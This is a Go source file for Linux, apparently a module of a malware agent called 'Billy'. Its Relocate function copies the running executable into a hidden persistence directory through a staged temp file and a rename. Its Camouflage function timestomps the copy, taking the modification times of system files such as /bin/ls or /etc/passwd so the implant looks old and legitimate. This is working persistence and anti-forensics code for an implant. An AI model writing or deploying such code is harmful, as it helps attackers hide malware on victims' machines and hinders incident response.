//go:build linux

package masquerading

import (
	"Billy/agent/internal/pathutil"
	"Billy/domain/constants"
	"fmt"
	"os"
	"time"
)

type linuxMasquerading struct{}

func newMasquerading() Masquerading {
	return &linuxMasquerading{}
}

func (m *linuxMasquerading) Relocate() (string, error) {
	if err := os.MkdirAll(constants.PersistenceDir_Linux, 0700); err != nil {
		return "", fmt.Errorf("cannot create persistence dir: %w", err)
	}

	selfPath, err := os.Executable()
	if err != nil {
		return "", fmt.Errorf("cannot resolve self path: %w", err)
	}

	if pathutil.SamePath(selfPath, constants.HiddenPath_Linux) {
		return constants.HiddenPath_Linux, nil
	}

	selfData, err := os.ReadFile(selfPath)
	if err != nil {
		return "", fmt.Errorf("cannot read self: %w", err)
	}

	tmpPath := constants.HiddenPath_Linux + ".tmp"
	if err := os.WriteFile(tmpPath, selfData, 0755); err != nil {
		return "", fmt.Errorf("cannot write staging copy: %w", err)
	}

	if err := os.Rename(tmpPath, constants.HiddenPath_Linux); err != nil {
		_ = os.Remove(tmpPath)
		return "", fmt.Errorf("cannot place final copy: %w", err)
	}

	info, err := os.Stat(constants.HiddenPath_Linux)
	if err != nil {
		return "", fmt.Errorf("final file missing: %w", err)
	}
	if info.Size() == 0 {
		return "", fmt.Errorf("final file is empty")
	}

	return constants.HiddenPath_Linux, nil
}

func Camouflage(path string) error {
	refTime := time.Now().Add(-96 * time.Hour)
	for _, ref := range []string{"/usr/bin/dbus-daemon", "/bin/ls", "/etc/passwd"} {
		if info, err := os.Stat(ref); err == nil {
			refTime = info.ModTime()
			break
		}
	}
	return os.Chtimes(path, refTime, refTime)
}

func (m *linuxMasquerading) Camouflage(path string) error {
	return Camouflage(path)
}
